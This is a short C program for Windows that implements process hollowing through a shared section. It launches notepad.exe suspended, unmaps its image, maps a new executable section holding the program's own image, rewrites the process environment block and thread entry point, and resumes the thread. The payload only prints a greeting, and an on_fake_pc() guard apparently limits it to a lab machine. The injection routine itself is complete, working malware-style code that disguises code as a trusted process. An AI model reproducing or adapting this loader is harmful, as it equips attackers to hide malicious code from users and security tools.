#include "guard.h"
typedef LONG (NTAPI *make)(HANDLE *, ACCESS_MASK, void *, LARGE_INTEGER *, ULONG, ULONG, HANDLE);
typedef LONG (NTAPI *map)(HANDLE, HANDLE, void **, ULONG_PTR, SIZE_T, LARGE_INTEGER *, SIZE_T *, DWORD, ULONG, ULONG);
typedef LONG (NTAPI *empty)(HANDLE, void *);
int main(int count, char **words) {
    if (!on_fake_pc()) return 1;
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, sizeof self);
    if (strstr(self, "notepad")) { say("hello from the shared copy\n"); return 0; }
    static unsigned char image[200000]; DWORD size = 0;
    HANDLE file = CreateFileA(self, GENERIC_READ, 1, NULL, OPEN_EXISTING, 0, NULL), section = 0;
    ReadFile(file, image, sizeof image, &size, NULL);
    IMAGE_NT_HEADERS *head = (IMAGE_NT_HEADERS *)(image + ((IMAGE_DOS_HEADER *)image)->e_lfanew);
    STARTUPINFOA start = { sizeof start }; PROCESS_INFORMATION made;
    char command[] = "C:\\Windows\\System32\\notepad.exe";
    if (!CreateProcessA(NULL, command, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &start, &made)) return 2;
    CONTEXT place = { .ContextFlags = CONTEXT_FULL };
    GetThreadContext(made.hThread, &place);
    HMODULE nt = GetModuleHandleA("ntdll.dll");
    void *old = NULL, *far_view = (void *)head->OptionalHeader.ImageBase; char *own = NULL; SIZE_T done, far_size = 0, own_size = 0;
#ifdef _WIN64
    char *peb = (char *)place.Rdx + 16;
#else
    char *peb = (char *)place.Ebx + 8;
#endif
    ReadProcessMemory(made.hProcess, peb, &old, sizeof old, &done);
    ((empty)GetProcAddress(nt, "NtUnmapViewOfSection"))(made.hProcess, old);
    LARGE_INTEGER room; room.QuadPart = head->OptionalHeader.SizeOfImage;
    ((make)GetProcAddress(nt, "NtCreateSection"))(&section, SECTION_ALL_ACCESS, 0, &room, PAGE_EXECUTE_READWRITE, SEC_COMMIT, 0);
    map view = (map)GetProcAddress(nt, "NtMapViewOfSection");
    void *wanted = far_view; LONG state = view(section, made.hProcess, &far_view, 0, 0, 0, &far_size, 2, 0, PAGE_EXECUTE_READWRITE);
    say("mapped %d %d\n", (int)state, far_view == wanted);
    view(section, GetCurrentProcess(), (void **)&own, 0, 0, 0, &own_size, 2, 0, PAGE_READWRITE);
    memcpy(own, image, head->OptionalHeader.SizeOfHeaders);
    IMAGE_SECTION_HEADER *part = IMAGE_FIRST_SECTION(head);
    for (int i = 0; i < head->FileHeader.NumberOfSections; i++) memcpy(own + part[i].VirtualAddress, image + part[i].PointerToRawData, part[i].SizeOfRawData);
    WriteProcessMemory(made.hProcess, peb, &far_view, sizeof far_view, &done);
#ifdef _WIN64
    place.Rcx = (DWORD64)far_view + head->OptionalHeader.AddressOfEntryPoint;
#else
    place.Eax = (DWORD)far_view + head->OptionalHeader.AddressOfEntryPoint;
#endif
    SetThreadContext(made.hThread, &place);
    ResumeThread(made.hThread);
    return 0;
}
